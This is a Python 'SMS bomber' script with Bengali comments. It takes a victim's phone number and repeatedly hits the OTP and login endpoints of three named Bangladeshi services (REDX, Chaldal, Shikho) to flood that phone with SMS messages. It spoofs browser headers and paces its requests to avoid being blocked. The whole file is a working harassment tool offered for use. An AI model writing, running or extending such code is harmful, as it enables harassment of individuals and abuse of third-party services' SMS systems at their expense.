import requests
import time
import os

def clear():
    os.system('clear')

def main():
    clear()
    print("========================================")
    print("      BD ULTIMATE SMS BOMBER v3.0       ")
    print("========================================")
    
    # ইউজার ইনপুট
    target = input("Enter Target Number (01XXXXXXXXX): ")
    try:
        limit = int(input("How many SMS to send?: "))
    except ValueError:
        limit = 5

    # নাম্বার ফরম্যাট ঠিক করা (৮৮ সহ এবং ছাড়া)
    redx_target = "88" + target if not target.startswith("88") else target
    clean_target = target if not target.startswith("88") else target[2:]

    # আপডেট করা কার্যকর এপিআই লিস্ট
    api_list = [
        {
            "name": "REDX",
            "method": "GET",
            "url": f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}",
            "data": None
        },
        {
            "name": "Chaldal",
            "method": "POST",
            "url": "https://chaldal.com/api/customer/SendLoginOtp",
            "data": {"phoneNumber": clean_target}
        },
        {
            "name": "Shikho",
            "method": "POST",
            "url": "https://api.shikho.com/v1/auth/send-otp",
            "data": {"phone": clean_target, "type": "login"}
        }
    ]

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
        "Content-Type": "application/json",
        "Referer": "https://redx.com.bd/"
    }

    print(f"\nBombing started on: {target} | Limit: {limit}\n")

    sent = 0
    while sent < limit:
        for api in api_list:
            if sent >= limit: break
            
            try:
                if api["method"] == "POST":
                    response = requests.post(api["url"], json=api["data"], headers=headers, timeout=10)
                else:
                    response = requests.get(api["url"], headers=headers, timeout=10)

                # সাকসেস চেক করা
                if response.status_code == 200:
                    sent += 1
                    print(f"[{sent}] SMS Sent via {api['name']} - Success!")
                else:
                    print(f"Failed via {api['name']} - Status: {response.status_code}")
            
            except:
                print(f"Error connecting to {api['name']}")

            # সার্ভার ব্লক এড়াতে ৩ সেকেন্ড বিরতি
            time.sleep(3)

    print("\n--- Process Completed! ---")

if __name__ == "__main__":
    main()
